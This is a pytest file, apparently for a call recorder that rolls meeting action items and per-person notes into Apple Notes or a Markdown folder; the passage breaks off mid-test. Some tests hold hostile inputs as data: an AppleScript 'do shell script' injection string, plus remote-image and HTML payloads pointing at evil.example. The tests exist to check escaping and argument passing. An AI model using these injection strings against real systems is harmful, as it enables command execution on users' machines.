    """Rolling-notes settings written flat in tests (actionItemsNote, peopleNotes, groupItems, …),
    as the destination's "rollingNotes" object; any other key (folder, account) stays as it is."""
    out, r = {}, {}
    for k, x in kw.items():
        if k == "actionItemsNote":
            r.setdefault("actionItems", {})["title"] = x
        elif k == "actionItems":
            r.setdefault("actionItems", {})["items"] = x
        elif k == "peopleNotes":
            if x is not False:
                r.setdefault("people", {})["who"] = "1:1" if x is True else x
        elif k in ("groupItems", "peopleNoteTitle"):
            r.setdefault("people", {})["groupItems" if k == "groupItems" else "title"] = x
        elif k in ("newest", "labels", "checklists"):
            r[k] = x
        elif k in ("blockHeading", "blockParts"):
            r["heading" if k == "blockHeading" else "parts"] = x
        else:
            out[k] = x
    if "people" in r and "who" not in r["people"]:
        r["people"]["who"] = "1:1"
    return {**out, "rollingNotes": r} if r else out


def _set(call, name, v):
    path = os.path.join(call, name)
    old = json.load(open(path)) if os.path.exists(path) else {}
    old.update(v)
    json.dump(old, open(path, "w"))


def _roll_conf(tmp_path, write_config, **dest):
    return write_config(conf(tmp_path, sharing={"internal": "n"},
                             destinations={"n": {"type": "apple-notes", **rn(**{"actionItemsNote": "Action items",
                                                                                "peopleNotes": True, **dest})}}))


def _rolled(notes, mark):
    return [n for n in notes.notes.values() if mark.casefold() in FakeNotes.lines(n)]


def _person_note(deliver, notes, email, name="Dana Cohen"):
    nid = f"x-coredata://ABC-123/ICNote/p{len(notes.notes) + 1}"
    notes.notes[nid] = {"body": f"<div><h1>1:1 · {name}</h1></div>\n<div>{rollup.person_marker(email)}</div>\n",
                        "account": "", "folder": ["Calls"]}
    return nid


GROUP_ACTIONS = [{"text": "Send the plan", "owner": "Alex", "due": "Friday"},
                 {"text": "Book the room", "owner": "unassigned"},
                 {"text": "Share the numbers", "owner": "Dana"},
                 {"text": "Review the draft", "owner": "Noa Levi"},
                 {"text": "Call the bank", "owner": "Someone Else"}]


def test_settings_check_for_action_items_and_people_notes(tmp_path):
    import cfg
    good = {"actionItemsNote": "Action items", "peopleNotes": True}
    assert cfg.check(conf(tmp_path, destinations={"n": {"type": "apple-notes", **rn(**good)}}, sharing={"internal": "n"})) == []
    for bad in ({"actionItemsNote": ""}, {"actionItemsNote": "a\nb"}, {"actionItemsNote": 3},
                {"actionItemsNote": "x" * 101}, {"actionItemsNote": "2026-01-01 Action items"}, {"peopleNotes": "yes"}):
        assert cfg.check(conf(tmp_path, destinations={"n": {"type": "apple-notes", **rn(**{**good, **bad})}},
                              sharing={"internal": "n"})), bad
    for raw in ({"rollingNotes": []}, {"rollingNotes": {"actionItemNote": "x"}}, {"rollingNotes": {"people": {"who": "1:1", "x": 1}}},
                {"rollingNotes": {"actionItems": "Action items"}}, {"rollingNotes": {"people": {}}}):
        assert cfg.check(conf(tmp_path, destinations={"n": {"type": "apple-notes", **raw}}, sharing={"internal": "n"})), raw


def test_without_the_settings_nothing_rolls(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = write_config(conf(tmp_path, sharing={"internal": "n"}, destinations={"n": {"type": "apple-notes"}}))
    assert deliver.deliver(c, call)
    assert len(notes.runs) == 1 and len(notes.notes) == 1


def test_one_on_one_starts_a_note_for_that_person_and_adds_to_the_bottom(tmp_path, call, write_config, notes):
    import shutil
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "Dana@Example.com"}]})
    c = _roll_conf(tmp_path, write_config)
    assert deliver.deliver(c, call)
    mark = rollup.person_marker("dana@example.com")
    (n,) = _rolled(notes, mark)
    assert n["body"].startswith("<div><h1>1:1 · Dana Cohen</h1></div>")
    assert "Acme wants the rollout in March." in n["body"] and "Rollout" in n["body"]
    assert "☐ Send the plan — Alex" in n["body"]
    assert "dana@example.com" not in n["body"].casefold()   # found by a hash, not the address
    # The next 1:1 with Dana goes under it, in the same note.
    nxt = os.path.join(os.path.dirname(call), "2026-01-09_1030-meet")
    shutil.copytree(call, nxt)
    os.remove(os.path.join(nxt, ".delivered.json"))
    _set(nxt, "result.json", {"one_line": "The rollout moved to April."})
    _set(nxt, "meta.json", {"startedAt": "2026-01-09T10:30:00+02:00"})
    assert deliver.deliver(c, nxt)
    (n,) = _rolled(notes, mark)
    assert n["body"].index("March") < n["body"].index("April")


def test_rerun_never_adds_an_entry_twice(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _roll_conf(tmp_path, write_config)
    assert deliver.deliver(c, call)
    st = json.load(open(os.path.join(call, ".delivered.json")))
    st["n"]["ok"] = False
    json.dump(st, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    (n,) = _rolled(notes, rollup.person_marker("dana@example.com"))
    assert n["body"].count("Acme wants the rollout") == 1
    (a,) = _rolled(notes, rollup.ACTIONS_MARK)
    assert a["body"].count("Send the plan") == 1
    assert len(notes.notes) == 3   # the call's own note, Dana's, the action items: no second copy of any


def test_action_items_note_holds_mine_and_unassigned_only(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "notes.json", {"actions": GROUP_ACTIONS})
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"},
                                          {"name": "Noa Levi", "email": "noa@example.com"}]})
    c = _roll_conf(tmp_path, write_config, peopleNotes=False)
    assert deliver.deliver(c, call)
    (a,) = _rolled(notes, rollup.ACTIONS_MARK)
    b = a["body"]
    assert b.startswith("<div><h1>Action items</h1></div>")
    assert "☐ Send the plan (due Friday)" in b and "☐ Book the room (no owner)" in b
    assert "Share the numbers" not in b and "Review the draft" not in b   # the invited people's
    assert "☐ Call the bank — Someone Else" in b   # matches no one on the call: never dropped from "mine"
    assert "Dana Cohen (Acme) — rollout plan" in b   # which call each block came from


def test_no_action_items_of_mine_adds_nothing(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "notes.json", {"actions": [{"text": "Share the numbers", "owner": "Dana"}]})
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _roll_conf(tmp_path, write_config, peopleNotes=False)
    assert deliver.deliver(c, call)
    assert _rolled(notes, rollup.ACTIONS_MARK) == [] and len(notes.runs) == 1


def test_group_call_adds_only_to_existing_notes_and_only_their_items(tmp_path, call, write_config, notes):
    import deliver
    inv = [{"name": "Dana Cohen", "email": "dana@example.com"}, {"name": "Noa Levi", "email": "noa@example.com"},
           {"name": "Sam Roe", "email": "sam@example.com"}]
    _set(call, "meta.json", {"invitees": inv})
    _set(call, "notes.json", {"actions": GROUP_ACTIONS})
    c = _roll_conf(tmp_path, write_config)
    dana = _person_note(deliver, notes, "dana@example.com")
    assert deliver.deliver(c, call)
    b = notes.notes[dana]["body"]
    assert "group call" in b and "Acme wants the rollout in March." in b
    assert "☐ Share the numbers" in b
    assert "Send the plan" not in b and "Review the draft" not in b and "Book the room" not in b
    # Noa has an item but no 1:1 note: none is made. Sam has neither.
    assert _rolled(notes, rollup.person_marker("noa@example.com")) == []
    assert _rolled(notes, rollup.person_marker("sam@example.com")) == []


def test_group_call_without_their_items_leaves_their_note_alone(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"},
                                          {"name": "Noa Levi", "email": "noa@example.com"}]})
    c = _roll_conf(tmp_path, write_config)
    dana = _person_note(deliver, notes, "dana@example.com")
    body = notes.notes[dana]["body"]
    assert deliver.deliver(c, call)
    assert notes.notes[dana]["body"] == body


def test_people_come_from_the_invite_never_from_the_notes(tmp_path, call, write_config, notes):
    """notes.json's participants and an action's owner are the model's (a guest steers what is
    said): they never make a 1:1 note, nor point an item at someone who wasn't invited."""
    import deliver
    _set(call, "meta.json", {"invitees": []})
    _set(call, "notes.json", {"participants": [{"name": "Dana Cohen", "email": "dana@example.com"}, {"name": "Alex"}],
                              "actions": [{"text": "Wire the money", "owner": "Dana Cohen"}]})
    c = _roll_conf(tmp_path, write_config)
    dana = _person_note(deliver, notes, "dana@example.com")
    body = notes.notes[dana]["body"]
    assert deliver.deliver(c, call)
    assert notes.notes[dana]["body"] == body
    # Dana's note, the call's own and the action-items note (the item matches no one on the call,
    # so it stays in "mine", with its owner's words): no new 1:1 note.
    assert len(notes.notes) == 3
    (a,) = _rolled(notes, rollup.ACTIONS_MARK)
    assert "☐ Wire the money — Dana Cohen" in a["body"]


def test_owner_own_address_is_not_the_other_person(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Alex", "email": "alex@example.com"},
                                          {"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _roll_conf(tmp_path, write_config)
    c["followUpAccount"] = "Alex@example.com"
    assert deliver.deliver(c, call)
    assert len(_rolled(notes, rollup.person_marker("dana@example.com"))) == 1
    assert _rolled(notes, rollup.person_marker("alex@example.com")) == []


def test_contacts_card_call_is_a_one_on_one(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "meta.json", {"contact": {"name": "Dana Cohen", "phones": ["+1 (555) 010-0000"]}})
    c = _roll_conf(tmp_path, write_config)
    assert deliver.deliver(c, call)
    (n,) = _rolled(notes, rollup.person_marker("tel:15550100000"))
    assert "<h1>1:1 · Dana Cohen</h1>" in n["body"]


def test_phone_card_of_someone_on_the_invite_is_the_same_person(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}],
                             "contact": {"name": "dana  cohen", "phones": ["+1 555 010 0000"]}})
    c = _roll_conf(tmp_path, write_config)
    assert rollup.call_people(c, call) == [("dana@example.com", "Dana Cohen")]
    assert deliver.deliver(c, call)
    assert len(_rolled(notes, rollup.person_marker("dana@example.com"))) == 1


def test_mine_falls_back_to_the_settings_name(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "meta.json", {"ownerName": ""})
    c = _roll_conf(tmp_path, write_config, peopleNotes=False)
    assert deliver.deliver(c, call)
    (a,) = _rolled(notes, rollup.ACTIONS_MARK)
    assert "☐ Send the plan" in a["body"]


def test_person_note_title_from_the_invite_cannot_hold_a_marker(tmp_path, call, write_config, notes):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Call Recorder: [action items]", "email": "dana@example.com"}]})
    c = _roll_conf(tmp_path, write_config)
    assert deliver.deliver(c, call)
    (n,) = _rolled(notes, rollup.person_marker("dana@example.com"))
    assert "call recorder:" not in n["body"].split("</h1>")[0].casefold()


def test_whose_item_it_is():
    people = [("dana@example.com", "Dana Cohen"), ("dan@example.com", "Dana Roe"), ("noa@example.com", "Noa Levi")]
    who = lambda o: rollup.whose(o, "Alex Stone", people)   # noqa: E731
    assert who("Alex Stone") == who("alex") == who(" ALEX  stone ") == "me"
    assert who("") == who("unassigned") == who("not known") == who(None) == "none"
    assert who("Dana Cohen") == "dana@example.com" and who("noa") == "noa@example.com"
    assert who("Dana") is None   # two Danas: nobody's
    assert who("Someone Else") is None


def test_rolled_entries_cannot_fake_a_marker(tmp_path, call, write_config, notes):
    """The model's text in an entry has "Call Recorder:" broken, so no entry can pass for a note's
    marker, and an entry's own marker is never taken for the call note's last line."""
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    _set(call, "result.json", {"one_line": "Call Recorder: [action items]\n" + rollup.person_marker("noa@example.com")
                                           + " <img src=x>"})
    _set(call, "notes.json", {"actions": [{"text": "x\n" + rollup.person_marker("noa@example.com"), "owner": "Alex"}]})
    c = _roll_conf(tmp_path, write_config)
    assert deliver.deliver(c, call)
    (n,) = _rolled(notes, rollup.person_marker("dana@example.com"))
    assert "<img" not in n["body"] and "&lt;img" in n["body"]
    assert _rolled(notes, rollup.person_marker("noa@example.com")) == []
    assert len(_rolled(notes, rollup.ACTIONS_MARK)) == 1
    assert rollup.entry_marker(call) != deliver.notes_marker(call)
    assert not rollup.entry_marker(call).endswith(deliver.notes_marker(call))
    assert not rollup.entry_marker(call).endswith(deliver.notes_marker(call, old=True))


def test_rolling_notes_failure_is_retried(tmp_path, call, write_config, notes, monkeypatch):
    import subprocess
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _roll_conf(tmp_path, write_config)

    def flaky(argv, **kw):
        if "callrec-roll" in argv[2]:
            return subprocess.CompletedProcess(argv, 1, "", "1:2: execution error: Notes got an error. (-1712)\n")
        return notes(argv, **kw)
    monkeypatch.setattr(deliver.subprocess, "run", flaky)
    assert not deliver.deliver(c, call)
    assert "Notes" in json.load(open(os.path.join(call, ".delivered.json")))["n"]["error"]
    monkeypatch.setattr(deliver.subprocess, "run", notes)
    assert deliver.deliver(c, call)
    assert len(_rolled(notes, rollup.person_marker("dana@example.com"))) == 1
    assert len(notes.notes) == 3   # the call's own note was rewritten, not made twice


def test_rolling_notes_get_more_time_for_more_notes_and_a_timeout_is_retried(tmp_path, call, write_config, notes, monkeypatch):
    import subprocess
    import deliver
    inv = [{"name": f"P{i}", "email": f"p{i}@example.com"} for i in range(20)]
    _set(call, "meta.json", {"invitees": inv})
    _set(call, "notes.json", {"actions": [{"text": f"Item {i}", "owner": f"P{i}"} for i in range(20)]})
    c = _roll_conf(tmp_path, write_config)
    for i in range(20):
        _person_note(deliver, notes, f"p{i}@example.com", f"P{i}")
    seen = []

    def slow(argv, **kw):
        if "callrec-roll" in argv[2]:
            seen.append(kw["timeout"])
            raise subprocess.TimeoutExpired(argv, kw["timeout"])
        return notes(argv, **kw)
    monkeypatch.setattr(deliver.subprocess, "run", slow)
    assert not deliver.deliver(c, call)
    assert deliver.NOTES_TIMEOUT < seen[0] <= deliver.ROLL_TIMEOUT
    monkeypatch.setattr(deliver.subprocess, "run", notes)
    assert deliver.deliver(c, call)
    assert all(f"Item {i}" in n["body"] for i in range(20) for n in _rolled(notes, rollup.person_marker(f"p{i}@example.com")))


def test_rolling_values_are_arguments_never_script(tmp_path, call, write_config, notes):
    import deliver
    evil = 'x" & (do shell script "open -a Calculator") & "'
    _set(call, "meta.json", {"invitees": [{"name": evil, "email": "dana@example.com"}]})
    c = _roll_conf(tmp_path, write_config, actionItemsNote=evil, folder=evil, account=evil)
    assert deliver.deliver(c, call)
    roll = notes.runs[-1]
    assert roll[:3] == [evil, "1", evil]
    assert evil not in deliver.ROLL_SCRIPT


def test_rolling_script_copies_a_notes_text_before_splitting_it():
    """Notes refuses "paragraphs of (plaintext of n)" (seen on a real Mac: every call after a note's
    first one failed); the text must be in a variable first. The stand-in above can't show this."""
    import deliver
    assert "paragraphs of (plaintext" not in deliver.ROLL_SCRIPT
    assert deliver.ROLL_SCRIPT.index("set t to plaintext of n") < deliver.ROLL_SCRIPT.index("paragraphs of t contains {marker}")


# ---------------------------------------------------------------- Apple Notes: real checklists

@pytest.fixture
def ticks(tmp_path, write_config, notes, monkeypatch):
    """A destination with checklists on, its shortcut on this Mac; no waiting."""
    import deliver
    import notes_shortcut
    monkeypatch.setattr(notes_shortcut, "supported", lambda path=None: True)
    monkeypatch.setattr(deliver.time, "sleep", lambda s: None)
    return _roll_conf(tmp_path, write_config, checklists=True)


def _again(call):
    """As if the delivery hadn't been noted: tried once more."""
    json.dump({"n": {"ok": False, "type": "apple-notes"}}, open(os.path.join(call, ".delivered.json"), "w"))


def test_checklists_setting_is_checked(tmp_path):
    import cfg
    for v, bad in ((True, False), (False, False), ("yes", True)):
        c = conf(tmp_path, destinations={"n": {"type": "apple-notes", **rn(checklists=v)}}, sharing={"internal": "n"})
        assert bool(cfg.check(c)) is bad


def test_checklists_are_added_by_the_shortcut_never_by_a_body(call, notes, ticks):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    assert deliver.deliver(ticks, call)
    assert [q["title"] for q in notes.shortcuts] == ["Action items", "1:1 · Dana Cohen"]
    assert "\n- [ ] Send the plan\n" in notes.shortcuts[0]["text"]
    assert "\n- [ ] Send the plan — Alex\n" in notes.shortcuts[1]["text"]
    roll = notes.runs[-1]
    assert roll[-2] == "" and roll[-7] == ""   # no block's file: the script sets no body (it would drop the ticks)
    _again(call)
    assert deliver.deliver(ticks, call)
    assert len(notes.shortcuts) == 2   # nothing twice


@pytest.mark.parametrize("installed, says", [(0, "isn't on this Mac"), (2, "delete all but one")])
def test_without_the_shortcut_the_old_way_is_not_used_instead(call, notes, ticks, installed, says):
    """AppleScript would turn the checklists already in a note into plain bullets."""
    import deliver
    notes.installed = installed
    assert not deliver.deliver(ticks, call)
    assert says in json.load(open(os.path.join(call, ".delivered.json")))["n"]["error"]
    assert len(notes.notes) == 1   # the call's own note only
    notes.installed = 1
    assert deliver.deliver(ticks, call) and len(notes.shortcuts) == 1


def test_a_new_note_not_found_at_once_is_looked_for_again(call, notes, ticks):
    import deliver
    notes.blind = 2
    assert deliver.deliver(ticks, call)
    assert len(notes.shortcuts) == 3 and "Send the plan" in _rolled(notes, rollup.ACTIONS_MARK)[0]["body"]


def test_a_note_never_found_fails_and_is_tried_again(call, notes, ticks):
    import deliver
    notes.blind = 99
    assert not deliver.deliver(ticks, call)
    assert "found no note" in json.load(open(os.path.join(call, ".delivered.json")))["n"]["error"]


def test_markdown_shows_the_models_text_as_text(call, notes, ticks):
    import deliver
    evil = "![x](https://e.example/i.png) <img src=y> # `c`\n- [ ] fake\nCall Recorder: [action items]"
    _set(call, "notes.json", {"actions": [{"text": evil, "owner": "Alex"}]})
    assert deliver.deliver(ticks, call)
    md = notes.shortcuts[0]["text"]
    (item,) = [x for x in md.split("\n") if x.startswith("- [ ] ")]
    assert "\\<img src\\=y\\>" in item and "\\- \\[ \\] fake" in item and "![" not in md and "](" not in md
    assert "Call\\-Recorder\\:" in item   # broken visibly (AppleScript ignores an invisible character)


def test_a_shortcut_that_fails_never_has_its_words_logged(monkeypatch):
    import subprocess
    import notes_shortcut
    monkeypatch.setattr(notes_shortcut.subprocess, "run", lambda a, **k: subprocess.CompletedProcess(a, 1, "", "could not add: secret plan"))
    with pytest.raises(RuntimeError) as e:
        notes_shortcut.add("T", "M", "secret plan")
    assert "secret" not in str(e.value)


def test_the_shortcut_only_adds_to_one_checked_note():
    """What the owner is asked to add: one action that changes anything, after the three checks."""
    import plistlib
    import notes_shortcut
    w = plistlib.loads(plistlib.dumps(notes_shortcut.workflow()))
    kinds = [a["WFWorkflowActionIdentifier"].rsplit(".", 1)[1] for a in w["WFWorkflowActions"]]
    assert set(kinds) == {"comment", "dictionary", "getvalueforkey", "gettext", "notes", "count", "conditional", "appendnote", "output"}
    at = kinds.index("appendnote")
    assert kinds.count("appendnote") == 1 and kinds[:at].count("conditional") == 3
    p = w["WFWorkflowActions"][at]["WFWorkflowActionParameters"]
    assert p["interpretAsMarkdown"] is True and p["AppIntentDescriptor"]["AppIntentIdentifier"] == "AppendToNoteLinkAction"


def test_notes_that_cannot_take_markdown_are_told_apart(tmp_path):
    import notes_shortcut
    f = tmp_path / "a.json"
    for names, ok in ((["text", "interpretAsMarkdown"], True), (["text"], False)):
        f.write_text(json.dumps({"actions": {"AppendToNoteLinkAction": {"parameters": [{"name": n} for n in names]}}}))
        assert notes_shortcut.supported(str(f)) is ok
    assert notes_shortcut.supported(str(tmp_path / "none")) is False


def test_a_person_without_a_name_is_called_by_their_address(tmp_path, call, write_config, notes):
    """An invite with no name, or the address as the name: not the note's title, and "Dana" is them."""
    c = _roll_conf(tmp_path, write_config)
    for name in ("", "dana.cohen@example.com"):
        _set(call, "meta.json", {"invitees": [{"name": name, "email": "dana.cohen@example.com"}]})
        people = rollup.call_people(c, call)
        assert people == [("dana.cohen@example.com", "Dana Cohen")] and rollup.whose("Dana", "Alex", people) == "dana.cohen@example.com"


def test_every_rolling_notes_line_has_a_word_no_other_note_has():
    """Shortcuts' search goes by words anywhere in a note: with only "action items" in the line it also
    found every call's own note, and refused (seen on a real Mac)."""
    for mark in (rollup.ACTIONS_MARK, rollup.person_marker("dana@example.com")):
        assert re.search(r" [0-9a-f]{16}\]$", mark)


# ---------------------------------------------------------------- rolling notes: any destination, options, styles

def _vault(tmp_path, write_config, **dest):
    return write_config(conf(tmp_path, destinations={"vault": {"type": "folder", "path": str(tmp_path / "Vault" / "Calls"),
                                                               **rn(**{"actionItemsNote": "Action items", "peopleNotes": True, **dest})}}))


def _later(call, name="2026-01-09_1030-meet", **result):
    import shutil
    nxt = os.path.join(os.path.dirname(call), name)
    shutil.copytree(call, nxt, ignore=shutil.ignore_patterns(".delivered.json"))
    if result:
        _set(nxt, "result.json", result)
    return nxt


def test_rolling_settings_check(tmp_path):
    import cfg
    base = {"type": "folder", "path": str(tmp_path / "Vault" / "Calls")}

    def bad(**kw):
        return cfg.check(conf(tmp_path, destinations={"vault": {**base, **rn(**kw)}}))
    assert not bad(actionItemsNote="Todo", actionItems="all", peopleNotes="everyone", groupItems="all",
                   peopleNoteTitle="{name} (1:1s)", newest="top", blockHeading="{weekday} {day} {month} — {title} ({type})",
                   blockParts=["actions", "summary"], labels={"actionItems": "Aufgaben", "noOwner": "", "due": "bis"})
    for kw in ({"actionItems": "some"}, {"peopleNotes": "yes"}, {"groupItems": "mine"}, {"peopleNoteTitle": "Dana"},
               {"peopleNoteTitle": "{name} {name}"}, {"peopleNoteTitle": "{name} {x}"}, {"newest": "middle"},
               {"blockHeading": "{when}"}, {"blockHeading": "a {"}, {"blockParts": []}, {"blockParts": ["summary", "summary"]},
               {"blockParts": ["transcript"]}, {"labels": {"other": "x"}}, {"labels": {"due": "a\nb"}}):
        assert bad(**kw), kw
    assert cfg.check(conf(tmp_path, destinations={"n": {"type": "apple-notes", **rn(newest="top")}},
                          sharing={"internal": "n"}))
    assert cfg.check(conf(tmp_path, destinations={"w": {"type": "webhook", "url": "https://example.com/x",
                                                        **rn(peopleNotes=True)}}, sharing={"internal": "w"}))
    assert bad(checklists=True)   # Apple Notes only


def test_folder_keeps_an_action_items_note_and_a_note_per_person(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    _set(call, "notes.json", {"actions": [{"text": "Send the plan", "owner": "Alex", "due": "Friday"},
                                          {"text": "Share the numbers", "owner": "Dana"}],
                              "subjects": [{"title": "Rollout", "detail": "March"}]})
    c = _vault(tmp_path, write_config)
    assert deliver.deliver(c, call)
    root = tmp_path / "Vault" / "Calls"
    person = (root / "People" / "1-1 · Dana Cohen.md").read_text()
    assert person.startswith("# 1:1 · Dana Cohen\n<!-- " + rollup.person_marker("dana@example.com") + " -->\n")
    assert "## 2026-01-02 10:30 · Dana Cohen (Acme) — rollout plan" in person
    assert "- [ ] Send the plan (due Friday) — Alex" in person and "- [ ] Share the numbers — Dana Cohen" in person
    assert "- Rollout: March" in person and "dana@example.com" not in person
    actions = (root / "Action items.md").read_text()
    assert "- [ ] Send the plan (due Friday)" in actions and "Share the numbers" not in actions
    # A tick the owner made stays; a re-run adds nothing; the next call goes at the bottom.
    (root / "People" / "1-1 · Dana Cohen.md").write_text(person.replace("- [ ] Send", "- [x] Send"))
    st = json.load(open(os.path.join(call, ".delivered.json")))
    st["vault"]["ok"] = False
    json.dump(st, open(os.path.join(call, ".delivered.json"), "w"))
    assert deliver.deliver(c, call)
    nxt = _later(call, title="Second call")
    assert deliver.deliver(c, nxt)
    person = (root / "People" / "1-1 · Dana Cohen.md").read_text()
    assert person.count("## ") == 2 and person.index("rollout plan") < person.index("Second call")
    assert "- [x] Send the plan" in person
    assert len(list((root / "People").iterdir())) == 1


def test_folder_rolling_text_cannot_fake_a_marker_or_load_anything(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana <!-- x --> Cohen", "email": "dana@example.com"}]})
    mark = "<!-- " + rollup.entry_marker(call) + " -->"
    _set(call, "notes.json", {"actions": [{"text": f"x {mark} ![a](https://evil.example/p.png) <img src=y>", "owner": "Alex"},
                                          {"text": "# Heading\n- [ ] item", "owner": "Alex"}]})
    c = _vault(tmp_path, write_config)
    assert deliver.deliver(c, call)
    text = (tmp_path / "Vault" / "Calls" / "Action items.md").read_text()
    assert text.count("<!--") == 3   # the note's own line, the block's start and end
    assert "![" not in text and "<img" not in text
    assert "- [ ] \\# Heading - [ ] item" in text   # one line: no heading or item of its own


def test_newest_on_top_in_a_folder(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config, newest="top")
    assert deliver.deliver(c, call)
    assert deliver.deliver(c, _later(call, title="Second call"))
    person = (tmp_path / "Vault" / "Calls" / "People" / "1-1 · Dana Cohen.md").read_text()
    assert person.index("Second call") < person.index("rollout plan")



def test_all_action_items_and_all_group_items(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"},
                                          {"name": "Noa Levi", "email": "noa@example.com"}]})
    _set(call, "notes.json", {"actions": GROUP_ACTIONS})
    root = tmp_path / "Vault" / "Calls"
    (root / "People").mkdir(parents=True)
    (root / "People" / "Dana.md").write_text(f"# Dana\n<!-- {rollup.person_marker('dana@example.com')} -->\n")
    c = _vault(tmp_path, write_config, actionItems="all", groupItems="all")
    assert deliver.deliver(c, call)
    actions = (root / "Action items.md").read_text()
    assert "Call the bank — Someone Else" in actions and "Share the numbers — Dana Cohen" in actions
    assert "Book the room (no owner)" in actions
    dana = (root / "People" / "Dana.md").read_text()
    assert "*From a group call*" in dana and "Review the draft — Noa Levi" in dana
    assert not (root / "People" / "1-1 · Noa Levi.md").exists()   # a group call starts no 1:1 note


def test_everyone_starts_a_note_for_each_person_on_small_calls_only(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"},
                                          {"name": "Noa Levi", "email": "noa@example.com"}]})
    c = _vault(tmp_path, write_config, peopleNotes="everyone")
    assert deliver.deliver(c, call)
    people = tmp_path / "Vault" / "Calls" / "People"
    assert sorted(x.name for x in people.iterdir()) == ["Dana Cohen.md", "Noa Levi.md"]
    assert "Acme wants the rollout in March." in (people / "Noa Levi.md").read_text()
    big = _later(call)
    _set(big, "meta.json", {"invitees": [{"name": f"P {i}", "email": f"p{i}@example.com"}
                                         for i in range(rollup.EVERYONE_MAX + 1)]})
    assert deliver.deliver(c, big)
    assert len(list(people.iterdir())) == 2


def test_block_style_heading_parts_labels_and_title(tmp_path, call, write_config):
    import deliver
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    _set(call, "notes.json", {"actions": [{"text": "Send the plan", "owner": "Alex", "due": "Friday"},
                                          {"text": "Book the room", "owner": "nobody"}],
                              "subjects": [{"title": "Rollout"}]})
    c = _vault(tmp_path, write_config, peopleNoteTitle="{name}", blockHeading="{weekday} {day} {month} {year}, {type}: {guest}",
               blockParts=["actions", "summary"],
               labels={"actionItems": "Aufgaben", "noOwner": "offen", "due": "bis"})
    assert deliver.deliver(c, call)
    person = (tmp_path / "Vault" / "Calls" / "People" / "Dana Cohen.md").read_text()
    assert "## Fri 2 Jan 2026, internal: Dana Cohen, Acme" in person
    assert "**Aufgaben**" in person and "Send the plan (bis Friday)" in person and "Book the room (offen)" in person
    assert "Rollout" not in person   # no subjects in this style
    assert person.index("Aufgaben") < person.index("Acme wants")
    assert rollup.heading({"started_at": "", "title": "T"}, rollup.options(rn(blockHeading="{date} · {title}"))) == "T"


def test_retype_takes_the_calls_blocks_out_of_the_rolling_notes(tmp_path, call, write_config, notes):
    import deliver
    import refile
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config)
    first = _later(call, "2026-01-01_0900-meet", title="Earlier call")
    assert deliver.deliver(c, first) and deliver.deliver(c, call)
    person = tmp_path / "Vault" / "Calls" / "People" / "1-1 · Dana Cohen.md"
    person.write_text(person.read_text() + "my own line\n")
    refile.tidy_destinations(c, call, [])
    text = person.read_text()
    assert "Earlier call" in text and "rollout plan" not in text and rollup.entry_marker(call) not in text
    assert "my own line" in text
    # Notes: the same, through the note's body.
    n = _roll_conf(tmp_path, write_config)
    assert deliver.deliver(n, first) and deliver.deliver(n, call)
    (note,) = _rolled(notes, rollup.person_marker("dana@example.com"))
    note["body"] += "<div>my own line</div>\n"
    refile.tidy_destinations(n, call, [])
    (note,) = _rolled(notes, rollup.person_marker("dana@example.com"))
    assert "Earlier call" in note["body"] and "rollout plan" not in note["body"]
    assert rollup.entry_marker(call) not in note["body"] and "my own line" in note["body"]
    assert _rolled(notes, rollup.entry_marker(call)) == []


def test_refiled_call_gets_its_block_written_again(tmp_path, call, write_config):
    import deliver
    import refile
    _set(call, "meta.json", {"invitees": [{"name": "Dana Cohen", "email": "dana@example.com"}]})
    c = _vault(tmp_path, write_config)
    assert deliver.deliver(c, call)
    _set(call, "result.json", {"one_line": "Rollout moved to April."})
    refile.tidy_destinations(c, call, ["vault"])
    assert deliver.deliver(c, call)
    person = (tmp_path / "Vault" / "Calls" / "People" / "1-1 · Dana Cohen.md").read_text()
    assert "April" in person and "rollout in March" not in person and person.count(rollup.entry_marker(call)) == 2


def test_cut_block_leaves_everything_else():
    import deliver
    E1, E2 = "Call Recorder: [entry a]", "Call Recorder: [entry b]"
    body = (f"<div><h1>Dana</h1></div>\n<div>Call Recorder: [person p]</div>\n<div><br></div>\n<div><h2>A</h2></div>\n<div>a</div>\n<div>{E1}</div>\n"
            f"<div>mine</div>\n<div><br></div>\n<div><h2>B</h2></div>\n<div>b</div>\n<div>{E2}</div>\n")
